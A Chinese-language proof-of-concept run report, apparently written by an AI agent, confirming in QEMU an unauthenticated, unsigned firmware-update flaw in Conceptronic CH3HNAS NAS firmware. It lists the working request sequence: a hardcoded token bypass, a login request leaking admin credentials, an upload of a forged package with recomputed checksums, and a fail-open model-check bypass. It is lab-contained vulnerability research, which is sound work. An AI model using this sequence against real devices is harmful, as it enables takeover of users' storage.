# B10-08 · PoC run (unauthenticated, unsigned firmware update)

**结论：漏洞在仿真的固件用户空间中得到动态确认。** 未修改的厂商 `setup.cgi`、`/bin/upload`、`login.cgi`、
`ajax.js` 和 httpd 在 QEMU 中照常运行；一个不带 Cookie、未登录的普通 HTTP 客户端上传了伪造的升级包，
随后 `Kernel_upgrade`、`Bootfs_upgrade`、`FileSystem_upgrade` 均返回 `-finish-`，并且厂商 `flashcp` 被以
`uImage.bin → /dev/mtd1`、`bootfs.bin → /dev/mtd2`、`filesystem.bin → /dev/mtd3` 的参数真实调用。

本文件描述 2026-12-29 11:40:01–11:43:02（UTC+8）的最后一次运行（`results.json` 的 `run`）。所有操作在本机
（`manakaao`）完成，产物只写在 `report_dir` 内。QEMU 已退出，转发端口只在当次启动期间有效。
启动记录（页面探测、启动失败分析）见上一级的 `README_run.md`。

## 可复核的结果

先看 `transcript.txt`（请求与响应正文）、`results.json`（每个请求的状态、耗时、字节数、判定）和 `http/*.raw`
（含状态行和头的完整响应）。串口日志 `console.log`，其中 `tmpwatch.N.txt` 记录来宾 `/tmp` 与 httpd 身份。

| # | 请求（均无 Cookie / 登录） | 响应 |
|---|---|---|
| 1 | `setup.cgi?Kernel_upgrade&/tmp/forged.tar&<ms>`，不带令牌 | 令牌门：`document.cookie = "2L:"`、`location.replace ('/login.htm')` |
| 2 | 同上，末尾加 `&Conceptronic2009` | 通过：`no`（尚未上传） |
| 3 | `login.cgi?webmaster&1&Conceptronic2009` | `admin:admin` |
| 4 | `POST /cgi-bin/upload`，`forged.tar` 583,680 字节 | `document.location='/firmware_upgrade.htm?path=/tmp/forged.tar'`，63.1 s |
| 5 | `Decompression` | 列出解包的 7 个文件；包内 bootfs 的 `/etc/model` = `CH3HNAS` |
| 6 | `Kernel_upgrade` | `/bin/flashcp uImage.bin /dev/mtd1`，md5 `114664fcbe312b4c29a380c17d35fc24` → `-finish-` |
| 7 | `Bootfs_upgrade` | `/bin/flashcp bootfs.bin /dev/mtd2`（原厂 bootfs）→ `-finish-` |
| 8 | `FileSystem_upgrade` | `/bin/flashcp filesystem.bin /dev/mtd3`，md5 `07b10bd56322d86b8383db0d6be3bd36`（2 KB 文本）→ `-finish-` |
| 9 | `tampered.tar`：伪造内核 + 原厂 `uImage.md5sum` | `error` |
| 10 | `othermodel.tar`：bootfs 的 model 为 `OTHERNAS` | `Decompression`：`OTHERNAS`；`Kernel_upgrade`：`error` |
| 11 | `bypass.tar`：同上，另含目录项 `model/` | `Decompression` 列出 `model/`；`Kernel_upgrade`：`-finish-`（fail-open） |

`forged.tar` 的内容见 `packages-manifest.txt`：`uImage.bin` 是原厂镜像的前 16 KiB 加 1 KiB 标记（17408 字节，
md5 与原厂 `1eebe81f…` 不同），`filesystem.bin` 是 2 KB 纯文本，两个 `.md5sum` 由 `poc/forge.py` 重算；`bootfs.bin`
保持原厂。httpd 以 `Uid: 0 0 0 0` 运行（`tmpwatch.1.txt`）。

## 实验环境与 lab 改动

- QEMU 10.2.1，`-M virt -cpu cortex-a15 -m 512M`，TCG 单线程，内核 `vmlinuz-6.1.0-50-armmp`，用户网络
  `restrict=on,ipv6=off`，仅一条 `127.0.0.1:<随机端口> → 192.168.0.35:80` 转发（`qemu.argv`）。
- 原厂用户空间：`bootfs.bin`（initramfs）+ `filesystem.bin`（SquashFS，作为 `/usr`），BusyBox init、`rc.sysinit`、
  httpd 等均为原厂文件。
- lab 改动全部列在 `lab/poc-lab-modifications.txt`：
  1. `service_mount_system` 替换 4 行（与上一轮 Codex 的 adapted 阶段相同，`lab/poc-storage.diff`）：VM 没有 MTD
     分区，把解出的 SquashFS 绑定挂载为 `/usr`，配置目录用易失目录。
  2. `/bin/flashcp` 换成替身（`lab/lab_flashcp.sh`）：先执行真实厂商二进制（保留为 `flashcp.real`）并打印其退出
     状态；只因 VM 没有 `/dev/mtdN` 而失败后，才把写入模拟为成功。真实输出：
     `While trying to open /dev/mtd1 for read/write access: No such file or directory`，退出状态 1。
  3. `/bin/mount` 垫片（`lab/lab_mount.sh`）：除 `-o loop` 外全部交给 BusyBox。替代内核 `CONFIG_BLK_DEV_LOOP=m`
     且没有 `loop.ko`，`setup.cgi:520` 的回环挂载无法执行；对这一种调用，用小型 ext2 读取器
     （`lab/ext2cat.go`）导出上传 bootfs 的 `etc/model`，使厂商比较逻辑（522-526 行）读到真实值。
- `lab/` 下的脚本与 `poc/emu/` 中发布的脚本逐字节相同。

## 未验证项

- 真实写入闪存和伪造镜像的启动（VM 没有闪存，厂商 `flashcp` 无法完成）。
- `setup.cgi?reboot`（未发送）。
- `path` 未加引号导致的命令注入（未测试）。
- 与原厂等大的 7 MB 升级包：仿真设备的上传速率只有约 10 KB/s（583 KB 用了 63 s），因此伪造镜像做得很小。

## 复现

在有同一份固件、工具和内核的服务器上，在 `report_dir` 下执行：

```sh
bash poc/emu/build_lab.sh C05-328_CH3HNAS_Firmware_Update_v2.4.11_Funplug.zip _work/lab
bash poc/emu/run_poc.sh _work/lab _work/lab/_work/unpack/Firmware/CH3HNAS-Funplug.2.4.11.bin _work/run
```

`build_lab.sh` 需要 `_work/lab/_work` 不存在；结束时删除 `_work/`。最后一次运行用的就是这两条命令
（`run_poc.stdout` 为其输出）。

## 清理

本次任务的 QEMU 进程（PID 484374、493137 等）均已退出，`pgrep -a qemu-system` 中没有 `-name B10-08-*` 的进程；
共享服务器上其他任务的 QEMU 未被触碰。固件文件未修改（sha256 `6147bc00…701a0`）。`_work/` 已删除。

## 更早的尝试（`discarded-runs/`）

- run1、run2：我自己的驱动里等待就绪的循环没有 `break`，误以为来宾卡住而手动停止（来宾正常）。
- run3：只发了令牌门请求，结果与最终运行一致。
- run4：用原厂等大的包上传，速度约 10 KB/s，停止。
- run5：完整成功，但在脚本打包进 `poc/emu/` 之前（flashcp 替身尚未打印身份和大小）。
- run6：第一次用打包脚本运行；`make_other_bootfs.sh` 里 debugfs 的 `write` 用了相对路径，"other model" 镜像里
  实际没有 `/etc/model`（`ext2cat: etc/model: not found`）。该脚本已修复并对最终运行生效。
